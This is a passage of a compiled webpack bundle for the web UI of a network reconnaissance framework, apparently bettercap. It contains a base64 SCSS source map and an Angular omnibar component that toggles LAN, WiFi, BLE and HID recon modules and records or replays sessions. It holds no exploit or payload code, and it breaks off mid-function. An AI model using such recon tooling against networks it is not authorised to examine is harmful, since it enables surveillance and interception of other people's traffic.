sourceMappingURL=data:application/json;base64,eyJ2ZXJzaW9uIjozLCJzb3VyY2VzIjpbInNyYy9hcHAvY29tcG9uZW50cy9vbW5pYmFyL0Q6XFxiZXR0ZXJjYXBcXG1vZHVsZXNcXHVpXFx3ZWItc3JjL3NyY1xcYXBwXFxjb21wb25lbnRzXFxvbW5pYmFyXFxvbW5pYmFyLmNvbXBvbmVudC5zY3NzIiwic3JjL2FwcC9jb21wb25lbnRzL29tbmliYXIvb21uaWJhci5jb21wb25lbnQuc2NzcyJdLCJuYW1lcyI6W10sIm1hcHBpbmdzIjoiQUFBQTtFQUNFLFlBQUE7RUFDQSxjQUFBO0VBQ0EseUJBQUE7RUFDQSxvQkFBQTtBQ0NGOztBRENBO0VBQ0Usc0JBQUE7RUFDQSxXQUFBO0FDRUY7O0FEQUE7OztFQUdFLHNCQUFBO0VBQ0EseUJBQUE7RUFDQSxXQUFBO0FDR0Y7O0FEREE7RUFDRSxpQkFBQTtBQ0lGOztBREZBO0VBQ0UseUJBQUE7RUFDQSxzQkFBQTtFQUNBLFdBQUE7QUNLRjs7QURIQTtFQUNFLGNBQUE7RUFDQSwyQkFBQTtFQUNBLGtCQUFBO0VBQ0EsZUFBQTtFQUNBLGdCQUFBO0VBQ0EsNEJBQUE7RUFDQSxzQkFBQTtFQUNBLHdDQUFBO0FDTUY7O0FESkE7RUFDRSxrQkFBQTtFQUNBLGNBQUE7RUFDQSxTQUFBO0VBQ0EsZ0JBQUE7QUNPRjs7QURMQTtFQUNFLFVBQUE7QUNRRjs7QUROQTtFQUNFLDZCQUFBO0VBQ0EsaUJBQUE7RUFDQSxtQkFBQTtFQUNBLGdCQUFBO0VBQ0EscUJBQUE7QUNTRjs7QURQQTtFQUNFLDRCQUFBO0VBQ0Esb0JBQUE7RUFDQSxrQkFBQTtFQUNBLGdCQUFBO0VBQ0EscUJBQUE7QUNVRjs7QURSQTtFQUNFLDBCQUFBO0VBQ0EsNkJBQUE7QUNXRjs7QURUQTtFQUNFLHlCQUFBO0VBQ0EsNEJBQUE7QUNZRiIsImZpbGUiOiJzcmMvYXBwL2NvbXBvbmVudHMvb21uaWJhci9vbW5pYmFyLmNvbXBvbmVudC5zY3NzIiwic291cmNlc0NvbnRlbnQiOlsiLm9tbmliYXIge1xyXG4gIHBhZGRpbmc6IDVweDtcclxuICBwYWRkaW5nLXRvcDogMDtcclxuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzQzYTQwO1xyXG4gIHBhZGRpbmctYm90dG9tOiAxMHB4O1xyXG59XHJcbi5vbW5pYmFyIGJ1dHRvbiB7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcclxuICBjb2xvcjogIzk5OTtcclxufVxyXG4ub21uaWJhciBpbnB1dCxcclxuLm9tbmliYXIgc2VsZWN0LFxyXG4ub21uaWJhciBsYWJlbCB7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcclxuICBib3JkZXI6IDFweCBzb2xpZCAjMzUzNTM1O1xyXG4gIGNvbG9yOiAjYWFhO1xyXG59XHJcbi5vbW5pYmFyIHNlbGVjdCB7XHJcbiAgZm9udC1zaXplOiAwLjhyZW07XHJcbn1cclxuLm9tbmliYXIgLmlucHV0LWdyb3VwLXRleHQge1xyXG4gIGJvcmRlcjogMXB4IHNvbGlkICMzNTM1MzU7XHJcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcclxuICBjb2xvcjogIzk5OTtcclxufVxyXG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlIHtcclxuICBkaXNwbGF5OiBibG9jaztcclxuICBoZWlnaHQ6IGNhbGMoMi4yNXJlbSArIDJweCk7XHJcbiAgcGFkZGluZzogMCAwLjc1cmVtO1xyXG4gIGZvbnQtc2l6ZTogMXJlbTtcclxuICBsaW5lLWhlaWdodDogMS41O1xyXG4gIGJhY2tncm91bmQtY2xpcDogcGFkZGluZy1ib3g7XHJcbiAgYm9yZGVyLXJhZGl1czogMC4yNXJlbTtcclxuICB0cmFuc2l0aW9uOiBib3gtc2hhZG93IDAuMTVzIGVhc2UtaW4tb3V0O1xyXG59XHJcbi5pbnB1dC1ncm91cCA+IC5jdXN0b20tcmFuZ2Uge1xyXG4gIHBvc2l0aW9uOiByZWxhdGl2ZTtcclxuICBmbGV4OiAxIDEgYXV0bztcclxuICB3aWR0aDogMSU7XHJcbiAgbWFyZ2luLWJvdHRvbTogMDtcclxufVxyXG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlOmZvY3VzIHtcclxuICB6LWluZGV4OiAzO1xyXG59XHJcbi5pbnB1dC1ncm91cC1zbSA+IC5jdXN0b20tcmFuZ2Uge1xyXG4gIGhlaWdodDogY2FsYygxLjgxMjVyZW0gKyAycHgpO1xyXG4gIHBhZGRpbmc6IDAgMC41cmVtO1xyXG4gIGZvbnQtc2l6ZTogMC44NzVyZW07XHJcbiAgbGluZS1oZWlnaHQ6IDEuNTtcclxuICBib3JkZXItcmFkaXVzOiAwLjJyZW07XHJcbn1cclxuLmlucHV0LWdyb3VwLWxnID4gLmN1c3RvbS1yYW5nZSB7XHJcbiAgaGVpZ2h0OiBjYWxjKDIuODc1cmVtICsgMnB4KTtcclxuICBwYWRkaW5nLWxlZnQ6IDAgMXJlbTtcclxuICBmb250LXNpemU6IDEuMjVyZW07XHJcbiAgbGluZS1oZWlnaHQ6IDEuNTtcclxuICBib3JkZXItcmFkaXVzOiAwLjNyZW07XHJcbn1cclxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZTpub3QoOmxhc3QtY2hpbGQpIHtcclxuICBib3JkZXItdG9wLXJpZ2h0LXJhZGl1czogMDtcclxuICBib3JkZXItYm90dG9tLXJpZ2h0LXJhZGl1czogMDtcclxufVxyXG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlOm5vdCg6Zmlyc3QtY2hpbGQpIHtcclxuICBib3JkZXItdG9wLWxlZnQtcmFkaXVzOiAwO1xyXG4gIGJvcmRlci1ib3R0b20tbGVmdC1yYWRpdXM6IDA7XHJcbn1cclxuLyojIHNvdXJjZU1hcHBpbmdVUkw9ZGF0YTphcHBsaWNhdGlvbi9qc29uO2Jhc2U2NCxleUoyWlhKemFXOXVJam96TENKemIzVnlZMlZ6SWpwYklpOVZjMlZ5Y3k5bGRtbHNjMjlqYTJWMEwwSmhhR0Z0ZFhRdlRHRmlMMkpsZEhSbGNtTmhjQzkxYVM5emNtTXZZWEJ3TDJOdmJYQnZibVZ1ZEhNdmIyMXVhV0poY2k5dmJXNXBZbUZ5TG1OdmJYQnZibVZ1ZEM1elkzTnpJaXdpYzNKakwyRndjQzlqYjIxd2IyNWxiblJ6TDI5dGJtbGlZWEl2YjIxdWFXSmhjaTVqYjIxd2IyNWxiblF1YzJOemN5SmRMQ0p1WVcxbGN5STZXMTBzSW0xaGNIQnBibWR6SWpvaVFVRkJRVHRGUVVOSkxGbEJRVUU3UlVGRFFTeGpRVUZCTzBWQlEwRXNlVUpCUVVFN1JVRkZRU3h2UWtGQlFUdEJRMEZLTzBGRVJVazdSVUZEU1N4elFrRkJRVHRGUVVOQkxGZEJRVUU3UVVOQlVqdEJSRWRKT3pzN1JVRkhTU3h6UWtGQlFUdEZRVU5CTEhsQ1FVRkJPMFZCUTBFc1YwRkJRVHRCUTBSU08wRkVVVWs3UlVGRFNTeHBRa0ZCUVR0QlEwNVNPMEZFVTBrN1JVRkRTU3g1UWtGQlFUdEZRVU5CTEhOQ1FVRkJPMFZCUTBFc1YwRkJRVHRCUTFCU08wRkVXVUU3UlVGRFJTeGpRVUZCTzBWQlEwRXNNa0pCUVVFN1JVRkRRU3hyUWtGQlFUdEZRVU5CTEdWQlFVRTdSVUZEUVN4blFrRkJRVHRGUVVOQkxEUkNRVUZCTzBWQlEwRXNjMEpCUVVFN1JVRkRRU3gzUTBGQlFUdEJRMVJHTzBGRVYwRTdSVUZEUlN4clFrRkJRVHRGUVVWQkxHTkJRVUU3UlVGRFFTeFRRVUZCTzBWQlEwRXNaMEpCUVVFN1FVTlNSanRCUkZWQk8wVkJRMFVzVlVGQlFUdEJRMUJHTzBGRVUwRTdSVUZEUlN3MlFrRkJRVHRGUVVOQkxHbENRVUZCTzBWQlEwRXNiVUpCUVVFN1JVRkRRU3huUWtGQlFUdEZRVU5CTEhGQ1FVRkJPMEZEVGtZN1FVUlJRVHRGUVVORkxEUkNRVUZCTzBWQlEwRXNiMEpCUVVFN1JVRkRRU3hyUWtGQlFUdEZRVU5CTEdkQ1FVRkJPMFZCUTBFc2NVSkJRVUU3UVVOTVJqdEJSRTlCTzBWQlEwVXNNRUpCUVVFN1JVRkRRU3cyUWtGQlFUdEJRMHBHTzBGRVRVRTdSVUZEUlN4NVFrRkJRVHRGUVVOQkxEUkNRVUZCTzBGRFNFWWlMQ0ptYVd4bElqb2ljM0pqTDJGd2NDOWpiMjF3YjI1bGJuUnpMMjl0Ym1saVlYSXZiMjF1YVdKaGNpNWpiMjF3YjI1bGJuUXVjMk56Y3lJc0luTnZkWEpqWlhORGIyNTBaVzUwSWpwYklpNXZiVzVwWW1GeUlIdGNiaUFnSUNCd1lXUmthVzVuT2lBMWNIZzdYRzRnSUNBZ2NHRmtaR2x1WnkxMGIzQTZJREE3WEc0Z0lDQWdZbUZqYTJkeWIzVnVaQzFqYjJ4dmNqb2dJek0wTTJFME1EdGNiaUFnSUNBdkx5QmliM0prWlhJdFltOTBkRzl0T2lBeGNIZ2djMjlzYVdRZ0l6SXlNanRjYmlBZ0lDQndZV1JrYVc1bkxXSnZkSFJ2YlRvZ01UQndlRHRjYmx4dUlDQWdJR0oxZEhSdmJpQjdYRzRnSUNBZ0lDQWdJR0poWTJ0bmNtOTFibVF0WTI5c2IzSTZJek16TXpzZ1hHNGdJQ0FnSUNBZ0lHTnZiRzl5T2lBak9UazVPMXh1SUNBZ0lIMWNibHh1SUNBZ0lHbHVjSFYwTEZ4dUlDQWdJSE5sYkdWamRDeGNiaUFnSUNCc1lXSmxiQ0I3WEc0Z0lDQWdJQ0FnSUdKaFkydG5jbTkxYm1RdFkyOXNiM0k2SXpNek16c2dYRzRnSUNBZ0lDQWdJR0p2Y21SbGNqb2dNWEI0SUhOdmJHbGtJQ016TlRNMU16VTdJRnh1SUNBZ0lDQWdJQ0JqYjJ4dmNqb2dJMkZoWVR0Y2JpQWdJQ0I5WEc1Y2JpQWdJQ0JzWVdKbGJDQjdYRzVjYmlBZ0lDQjlYRzVjYmlBZ0lDQnpaV3hsWTNRZ2UxeHVJQ0FnSUNBZ0lDQm1iMjUwTFhOcGVtVTZJQzQ0Y21WdE8xeHVJQ0FnSUgxY2JseHVJQ0FnSUM1cGJuQjFkQzFuY205MWNDMTBaWGgwSUh0Y2JpQWdJQ0FnSUNBZ1ltOXlaR1Z5T2lBeGNIZ2djMjlzYVdRZ0l6TTFNelV6TlRzZ1hHNGdJQ0FnSUNBZ0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNkl6TXpNenNnWEc0Z0lDQWdJQ0FnSUdOdmJHOXlPaUFqT1RrNU8xeHVJQ0FnSUgxY2JuMWNibHh1THk4Z2FIUjBjSE02THk5bmFYUm9kV0l1WTI5dEwzUjNZbk12WW05dmRITjBjbUZ3TDJsemMzVmxjeTh5TnpVM01seHVMbWx1Y0hWMExXZHliM1Z3SUQ0Z0xtTjFjM1J2YlMxeVlXNW5aU0I3WEc0Z0lHUnBjM0JzWVhrNklHSnNiMk5yTzF4dUlDQm9aV2xuYUhRNklHTmhiR01vTWk0eU5YSmxiU0FySURKd2VDazdYRzRnSUhCaFpHUnBibWM2SURBZ0xqYzFjbVZ0TzF4dUlDQm1iMjUwTFhOcGVtVTZJREZ5WlcwN1hHNGdJR3hwYm1VdGFHVnBaMmgwT2lBeExqVTdYRzRnSUdKaFkydG5jbTkxYm1RdFkyeHBjRG9nY0dGa1pHbHVaeTFpYjNnN1hHNGdJR0p2Y21SbGNpMXlZV1JwZFhNNklDNHlOWEpsYlR0Y2JpQWdkSEpoYm5OcGRHbHZiam9nWW05NExYTm9ZV1J2ZHlBdU1UVnpJR1ZoYzJVdGFXNHRiM1YwTzF4dWZWeHVMbWx1Y0hWMExXZHliM1Z3SUQ0Z0xtTjFjM1J2YlMxeVlXNW5aU0I3WEc0Z0lIQnZjMmwwYVc5dU9pQnlaV3hoZEdsMlpUdGNiaUFnTFcxekxXWnNaWGc2SURFZ01TQmhkWFJ2TzF4dUlDQm1iR1Y0T2lBeElERWdZWFYwYnp0Y2JpQWdkMmxrZEdnNklERWxPMXh1SUNCdFlYSm5hVzR0WW05MGRHOXRPaUF3TzF4dWZWeHVMbWx1Y0hWMExXZHliM1Z3SUQ0Z0xtTjFjM1J2YlMxeVlXNW5aVHBtYjJOMWN5QjdYRzRnSUhvdGFXNWtaWGc2SURNN1hHNTlYRzR1YVc1d2RYUXRaM0p2ZFhBdGMyMGdQaUF1WTNWemRHOXRMWEpoYm1kbElIdGNiaUFnYUdWcFoyaDBPaUJqWVd4aktERXVPREV5TlhKbGJTQXJJREp3ZUNrN1hHNGdJSEJoWkdScGJtYzZJREFnTGpWeVpXMDdYRzRnSUdadmJuUXRjMmw2WlRvZ0xqZzNOWEpsYlR0Y2JpQWdiR2x1WlMxb1pXbG5hSFE2SURFdU5UdGNiaUFnWW05eVpHVnlMWEpoWkdsMWN6b2dMakp5WlcwN1hHNTlYRzR1YVc1d2RYUXRaM0p2ZFhBdGJHY2dQaUF1WTNWemRHOXRMWEpoYm1kbElIdGNiaUFnYUdWcFoyaDBPaUJqWVd4aktESXVPRGMxY21WdElDc2dNbkI0S1R0Y2JpQWdjR0ZrWkdsdVp5MXNaV1owT2lBd0lERnlaVzA3WEc0Z0lHWnZiblF0YzJsNlpUb2dNUzR5TlhKbGJUdGNiaUFnYkdsdVpTMW9aV2xuYUhRNklERXVOVHRjYmlBZ1ltOXlaR1Z5TFhKaFpHbDFjem9nTGpOeVpXMDdYRzU5WEc0dWFXNXdkWFF0WjNKdmRYQWdQaUF1WTNWemRHOXRMWEpoYm1kbE9tNXZkQ2c2YkdGemRDMWphR2xzWkNrZ2UxeHVJQ0JpYjNKa1pYSXRkRzl3TFhKcFoyaDBMWEpoWkdsMWN6b2dNRHRjYmlBZ1ltOXlaR1Z5TFdKdmRIUnZiUzF5YVdkb2RDMXlZV1JwZFhNNklEQTdYRzU5WEc0dWFXNXdkWFF0WjNKdmRYQWdQaUF1WTNWemRHOXRMWEpoYm1kbE9tNXZkQ2c2Wm1seWMzUXRZMmhwYkdRcElIdGNiaUFnWW05eVpHVnlMWFJ2Y0Mxc1pXWjBMWEpoWkdsMWN6b2dNRHRjYmlBZ1ltOXlaR1Z5TFdKdmRIUnZiUzFzWldaMExYSmhaR2wxY3pvZ01EdGNibjFjYmx4dVhHNGlMQ0l1YjIxdWFXSmhjaUI3WEc0Z0lIQmhaR1JwYm1jNklEVndlRHRjYmlBZ2NHRmtaR2x1WnkxMGIzQTZJREE3WEc0Z0lHSmhZMnRuY205MWJtUXRZMjlzYjNJNklDTXpORE5oTkRBN1hHNGdJSEJoWkdScGJtY3RZbTkwZEc5dE9pQXhNSEI0TzF4dWZWeHVMbTl0Ym1saVlYSWdZblYwZEc5dUlIdGNiaUFnWW1GamEyZHliM1Z1WkMxamIyeHZjam9nSXpNek16dGNiaUFnWTI5c2IzSTZJQ001T1RrN1hHNTlYRzR1YjIxdWFXSmhjaUJwYm5CMWRDeGNiaTV2Ylc1cFltRnlJSE5sYkdWamRDeGNiaTV2Ylc1cFltRnlJR3hoWW1Wc0lIdGNiaUFnWW1GamEyZHliM1Z1WkMxamIyeHZjam9nSXpNek16dGNiaUFnWW05eVpHVnlPaUF4Y0hnZ2MyOXNhV1FnSXpNMU16VXpOVHRjYmlBZ1kyOXNiM0k2SUNOaFlXRTdYRzU5WEc0dWIyMXVhV0poY2lCelpXeGxZM1FnZTF4dUlDQm1iMjUwTFhOcGVtVTZJREF1T0hKbGJUdGNibjFjYmk1dmJXNXBZbUZ5SUM1cGJuQjFkQzFuY205MWNDMTBaWGgwSUh0Y2JpQWdZbTl5WkdWeU9pQXhjSGdnYzI5c2FXUWdJek0xTXpVek5UdGNiaUFnWW1GamEyZHliM1Z1WkMxamIyeHZjam9nSXpNek16dGNiaUFnWTI5c2IzSTZJQ001T1RrN1hHNTlYRzVjYmk1cGJuQjFkQzFuY205MWNDQStJQzVqZFhOMGIyMHRjbUZ1WjJVZ2UxeHVJQ0JrYVhOd2JHRjVPaUJpYkc5amF6dGNiaUFnYUdWcFoyaDBPaUJqWVd4aktESXVNalZ5WlcwZ0t5QXljSGdwTzF4dUlDQndZV1JrYVc1bk9pQXdJREF1TnpWeVpXMDdYRzRnSUdadmJuUXRjMmw2WlRvZ01YSmxiVHRjYmlBZ2JHbHVaUzFvWldsbmFIUTZJREV1TlR0Y2JpQWdZbUZqYTJkeWIzVnVaQzFqYkdsd09pQndZV1JrYVc1bkxXSnZlRHRjYmlBZ1ltOXlaR1Z5TFhKaFpHbDFjem9nTUM0eU5YSmxiVHRjYmlBZ2RISmhibk5wZEdsdmJqb2dZbTk0TFhOb1lXUnZkeUF3TGpFMWN5QmxZWE5sTFdsdUxXOTFkRHRjYm4xY2JseHVMbWx1Y0hWMExXZHliM1Z3SUQ0Z0xtTjFjM1J2YlMxeVlXNW5aU0I3WEc0Z0lIQnZjMmwwYVc5dU9pQnlaV3hoZEdsMlpUdGNiaUFnTFcxekxXWnNaWGc2SURFZ01TQmhkWFJ2TzF4dUlDQm1iR1Y0T2lBeElERWdZWFYwYnp0Y2JpQWdkMmxrZEdnNklERWxPMXh1SUNCdFlYSm5hVzR0WW05MGRHOXRPaUF3TzF4dWZWeHVYRzR1YVc1d2RYUXRaM0p2ZFhBZ1BpQXVZM1Z6ZEc5dExYSmhibWRsT21adlkzVnpJSHRjYmlBZ2VpMXBibVJsZURvZ016dGNibjFjYmx4dUxtbHVjSFYwTFdkeWIzVndMWE50SUQ0Z0xtTjFjM1J2YlMxeVlXNW5aU0I3WEc0Z0lHaGxhV2RvZERvZ1kyRnNZeWd4TGpneE1qVnlaVzBnS3lBeWNIZ3BPMXh1SUNCd1lXUmthVzVuT2lBd0lEQXVOWEpsYlR0Y2JpQWdabTl1ZEMxemFYcGxPaUF3TGpnM05YSmxiVHRjYmlBZ2JHbHVaUzFvWldsbmFIUTZJREV1TlR0Y2JpQWdZbTl5WkdWeUxYSmhaR2wxY3pvZ01DNHljbVZ0TzF4dWZWeHVYRzR1YVc1d2RYUXRaM0p2ZFhBdGJHY2dQaUF1WTNWemRHOXRMWEpoYm1kbElIdGNiaUFnYUdWcFoyaDBPaUJqWVd4aktESXVPRGMxY21WdElDc2dNbkI0S1R0Y2JpQWdjR0ZrWkdsdVp5MXNaV1owT2lBd0lERnlaVzA3WEc0Z0lHWnZiblF0YzJsNlpUb2dNUzR5TlhKbGJUdGNiaUFnYkdsdVpTMW9aV2xuYUhRNklERXVOVHRjYmlBZ1ltOXlaR1Z5TFhKaFpHbDFjem9nTUM0emNtVnRPMXh1ZlZ4dVhHNHVhVzV3ZFhRdFozSnZkWEFnUGlBdVkzVnpkRzl0TFhKaGJtZGxPbTV2ZENnNmJHRnpkQzFqYUdsc1pDa2dlMXh1SUNCaWIzSmtaWEl0ZEc5d0xYSnBaMmgwTFhKaFpHbDFjem9nTUR0Y2JpQWdZbTl5WkdWeUxXSnZkSFJ2YlMxeWFXZG9kQzF5WVdScGRYTTZJREE3WEc1OVhHNWNiaTVwYm5CMWRDMW5jbTkxY0NBK0lDNWpkWE4wYjIwdGNtRnVaMlU2Ym05MEtEcG1hWEp6ZEMxamFHbHNaQ2tnZTF4dUlDQmliM0prWlhJdGRHOXdMV3hsWm5RdGNtRmthWFZ6T2lBd08xeHVJQ0JpYjNKa1pYSXRZbTkwZEc5dExXeGxablF0Y21Ga2FYVnpPaUF3TzF4dWZTSmRmUT09ICovIiwiLm9tbmliYXIge1xuICBwYWRkaW5nOiA1cHg7XG4gIHBhZGRpbmctdG9wOiAwO1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzQzYTQwO1xuICBwYWRkaW5nLWJvdHRvbTogMTBweDtcbn1cblxuLm9tbmliYXIgYnV0dG9uIHtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcbiAgY29sb3I6ICM5OTk7XG59XG5cbi5vbW5pYmFyIGlucHV0LFxuLm9tbmliYXIgc2VsZWN0LFxuLm9tbmliYXIgbGFiZWwge1xuICBiYWNrZ3JvdW5kLWNvbG9yOiAjMzMzO1xuICBib3JkZXI6IDFweCBzb2xpZCAjMzUzNTM1O1xuICBjb2xvcjogI2FhYTtcbn1cblxuLm9tbmliYXIgc2VsZWN0IHtcbiAgZm9udC1zaXplOiAwLjhyZW07XG59XG5cbi5vbW5pYmFyIC5pbnB1dC1ncm91cC10ZXh0IHtcbiAgYm9yZGVyOiAxcHggc29saWQgIzM1MzUzNTtcbiAgYmFja2dyb3VuZC1jb2xvcjogIzMzMztcbiAgY29sb3I6ICM5OTk7XG59XG5cbi5pbnB1dC1ncm91cCA+IC5jdXN0b20tcmFuZ2Uge1xuICBkaXNwbGF5OiBibG9jaztcbiAgaGVpZ2h0OiBjYWxjKDIuMjVyZW0gKyAycHgpO1xuICBwYWRkaW5nOiAwIDAuNzVyZW07XG4gIGZvbnQtc2l6ZTogMXJlbTtcbiAgbGluZS1oZWlnaHQ6IDEuNTtcbiAgYmFja2dyb3VuZC1jbGlwOiBwYWRkaW5nLWJveDtcbiAgYm9yZGVyLXJhZGl1czogMC4yNXJlbTtcbiAgdHJhbnNpdGlvbjogYm94LXNoYWRvdyAwLjE1cyBlYXNlLWluLW91dDtcbn1cblxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZSB7XG4gIHBvc2l0aW9uOiByZWxhdGl2ZTtcbiAgZmxleDogMSAxIGF1dG87XG4gIHdpZHRoOiAxJTtcbiAgbWFyZ2luLWJvdHRvbTogMDtcbn1cblxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZTpmb2N1cyB7XG4gIHotaW5kZXg6IDM7XG59XG5cbi5pbnB1dC1ncm91cC1zbSA+IC5jdXN0b20tcmFuZ2Uge1xuICBoZWlnaHQ6IGNhbGMoMS44MTI1cmVtICsgMnB4KTtcbiAgcGFkZGluZzogMCAwLjVyZW07XG4gIGZvbnQtc2l6ZTogMC44NzVyZW07XG4gIGxpbmUtaGVpZ2h0OiAxLjU7XG4gIGJvcmRlci1yYWRpdXM6IDAuMnJlbTtcbn1cblxuLmlucHV0LWdyb3VwLWxnID4gLmN1c3RvbS1yYW5nZSB7XG4gIGhlaWdodDogY2FsYygyLjg3NXJlbSArIDJweCk7XG4gIHBhZGRpbmctbGVmdDogMCAxcmVtO1xuICBmb250LXNpemU6IDEuMjVyZW07XG4gIGxpbmUtaGVpZ2h0OiAxLjU7XG4gIGJvcmRlci1yYWRpdXM6IDAuM3JlbTtcbn1cblxuLmlucHV0LWdyb3VwID4gLmN1c3RvbS1yYW5nZTpub3QoOmxhc3QtY2hpbGQpIHtcbiAgYm9yZGVyLXRvcC1yaWdodC1yYWRpdXM6IDA7XG4gIGJvcmRlci1ib3R0b20tcmlnaHQtcmFkaXVzOiAwO1xufVxuXG4uaW5wdXQtZ3JvdXAgPiAuY3VzdG9tLXJhbmdlOm5vdCg6Zmlyc3QtY2hpbGQpIHtcbiAgYm9yZGVyLXRvcC1sZWZ0LXJhZGl1czogMDtcbiAgYm9yZGVyLWJvdHRvbS1sZWZ0LXJhZGl1czogMDtcbn1cblxuIl19 */"

/***/ }),

/***/ "./src/app/components/omnibar/omnibar.component.ts":
/*!*********************************************************!*\
  !*** ./src/app/components/omnibar/omnibar.component.ts ***!
  \*********************************************************/
/*! exports provided: OmnibarComponent */
/***/ (function(module, __webpack_exports__, __webpack_require__) {

"use strict";
__webpack_require__.r(__webpack_exports__);
/* harmony export (binding) */ __webpack_require__.d(__webpack_exports__, "OmnibarComponent", function() { return OmnibarComponent; });
/* harmony import */ var tslib__WEBPACK_IMPORTED_MODULE_0__ = __webpack_require__(/*! tslib */ "./node_modules/tslib/tslib.es6.js");
/* harmony import */ var _angular_core__WEBPACK_IMPORTED_MODULE_1__ = __webpack_require__(/*! @angular/core */ "./node_modules/@angular/core/fesm5/core.js");
/* harmony import */ var _angular_router__WEBPACK_IMPORTED_MODULE_2__ = __webpack_require__(/*! @angular/router */ "./node_modules/@angular/router/fesm5/router.js");
/* harmony import */ var rxjs_operators__WEBPACK_IMPORTED_MODULE_3__ = __webpack_require__(/*! rxjs/operators */ "./node_modules/rxjs/_esm5/operators/index.js");
/* harmony import */ var _services_omnibar_service__WEBPACK_IMPORTED_MODULE_4__ = __webpack_require__(/*! ../../services/omnibar.service */ "./src/app/services/omnibar.service.ts");
/* harmony import */ var _services_api_service__WEBPACK_IMPORTED_MODULE_5__ = __webpack_require__(/*! ../../services/api.service */ "./src/app/services/api.service.ts");
/* harmony import */ var ngx_toastr__WEBPACK_IMPORTED_MODULE_6__ = __webpack_require__(/*! ngx-toastr */ "./node_modules/ngx-toastr/fesm5/ngx-toastr.js");







// due to https://github.com/ng-bootstrap/ng-bootstrap/issues/917
var handlers = [];
var params = [];
var OmnibarComponent = /** @class */ (function () {
    function OmnibarComponent(svc, api, toastr, router) {
        this.svc = svc;
        this.api = api;
        this.toastr = toastr;
        this.router = router;
        this.modules = {};
        this.clearCmd = "";
        this.restorePause = false;
        this.withCmd = false;
        this.withLimit = false;
        this.withIfaces = false;
        this.enabled = {};
        this.cmd = '';
        this.ifaces = [];
        this.rest = null;
        this.configs = {
            '/lan': {
                'modules': {
                    'net.recon': 'net.recon',
                    'net.probe': 'net.probe'
                },
                'clearCmd': 'net.clear',
                'withCmd': true
            },
            '/wifi': {
                'modules': { 'wifi': 'wifi.recon' },
                'clearCmd': 'wifi.clear',
                'withCmd': true,
                'withIfaces': true
            },
            '/ble': {
                'modules': { 'ble.recon': 'ble.recon' },
                'clearCmd': 'ble.clear',
                'withCmd': true
            },
            '/hid': {
                'modules': { 'hid': 'hid.recon' },
                'clearCmd': 'hid.clear',
                'withCmd': true,
            },
            '/gps': {
                'modules': { 'gps': 'gps' },
                'withCmd': true,
            },
            '/caplets': {
                'withCmd': true
            },
            '/advanced': {
                'withCmd': true
            },
            '/events': {
                'clearCmd': 'events.clear',
                'withCmd': true,
                'withLimit': true
            },
        };
    }
    OmnibarComponent.prototype.ngOnInit = function () {
        var _this = this;
        this.router.events
            .subscribe(function (event) {
            if (event instanceof _angular_router__WEBPACK_IMPORTED_MODULE_2__["NavigationStart"]) {
                _this.updateState(event.url);
            }
        });
        this.updateState(this.router.url);
        this.update();
        this.api.onNewData.subscribe(function (session) {
            _this.update();
            if (_this.restorePause) {
                _this.restorePause = false;
                _this.api.paused = true;
            }
        });
    };
    OmnibarComponent.prototype.showRecordModal = function () {
        $('#recordFile').val('~/wisewater-session.record');
        // https://stackoverflow.com/questions/10636667/bootstrap-modal-appearing-under-background
        $('#recordModal').appendTo('body').modal('show');
    };
    OmnibarComponent.prototype.doRecord = function () {
        $('#recordModal').modal('hide');
        var file = $('#recordFile').val();
        this.api.cmd("api.rest.record " + file);
    };
    OmnibarComponent.prototype.stopRecording = function () {
        this.api.cmd("api.rest.record off");
    };
    OmnibarComponent.prototype.showReplayModal = function () {
        $('#replayFile').val('~/wisewater-session.record');
        // https://stackoverflow.com/questions/10636667/bootstrap-modal-appearing-under-background
        $('#replayModal').appendTo('body').modal('show');
    };
    OmnibarComponent.prototype.doReplay = function () {
        $('#replayModal').modal('hide');
        var file = $('#replayFile').val();
        this.api.cmd("api.rest.replay " + file);
        this.rest.state.load_progress = 0.0;
        $('#loadingModal').appendTo('body').modal({
            backdrop: 'static',
            keyboard: false
        });
    };
    OmnibarComponent.prototype.curReplaytime = function () {
        var cur = new Date(Date.parse(this.api.session.polled_at));
        var start = new Date(Date.parse(this.rest.state.rec_started));
        var diff = cur.getTime() - start.getTime();
        return String(Math.floor(diff / 1000));
    };
    OmnibarComponent.prototype.setReplayFrame = function (frame) {
        this.rest.state.rec_cur_frame =
            this.api.sessionFrom =
                this.api.eventsFrom = frame;
        var wasPaused = this.api.paused;
        // unpause, wait for an update and restore pause if needed
        this.api.paused = false;
        if (wasPaused) {
            this.restorePause = true;
        }
    };
    OmnibarComponent.prototype.stopReplaying = function () {
        this.api.cmd("api.rest.replay off");
    };
    OmnibarComponent.prototype.replayPerc = function () {
        var perc = parseInt(String((this.rest.state.rec_cur_frame / this.rest.state.rec_frames) * 100));
        return String(perc);
    };
    OmnibarComponent.prototype.updateState = function (url) {
        this.modules = {};
        this.clearCmd = '';
        this.withCmd = true;
        this.withLimit = false;
        this.withIfaces = false;
        for (var path in this.configs) {
            if (url.indexOf(path) === 0) {
                for (var attr in this.configs[path]) {
                    this[attr] = this.configs[path][attr];
                }
                return;
            }
        }
    };
    OmnibarComponent.prototype.update = function () {
        this.rest = this.api.module('api.rest');
        if (this.rest.state.load_progress == 100.0) {
            $('#loadingModal').modal('hide');
        }
        handlers = [];
        params = [];
        for (var i = 0; i < this.api.session.modules.length; i++) {
            var mod = this.api.session.modules[i];
            this.enabled[mod.name] = mod.running;
            for (var j = 0; j < mod.handlers.length; j++) {
                handlers.push(mod.handlers[j].name);
            }
            for (var name_1 in mod.parameters) {
                params.push(mod.parameters[name_1].name);
            }
        }
        this.ifaces = [];
        for (var i = 0; i < this.api.session.interfaces.length; i++) {
            var iface = this.api.session.interfaces[i];
            if (iface.addresses.length == 0 && !iface.flags.includes('LOOPBACK')) {
                this.ifaces.push(iface);
            }
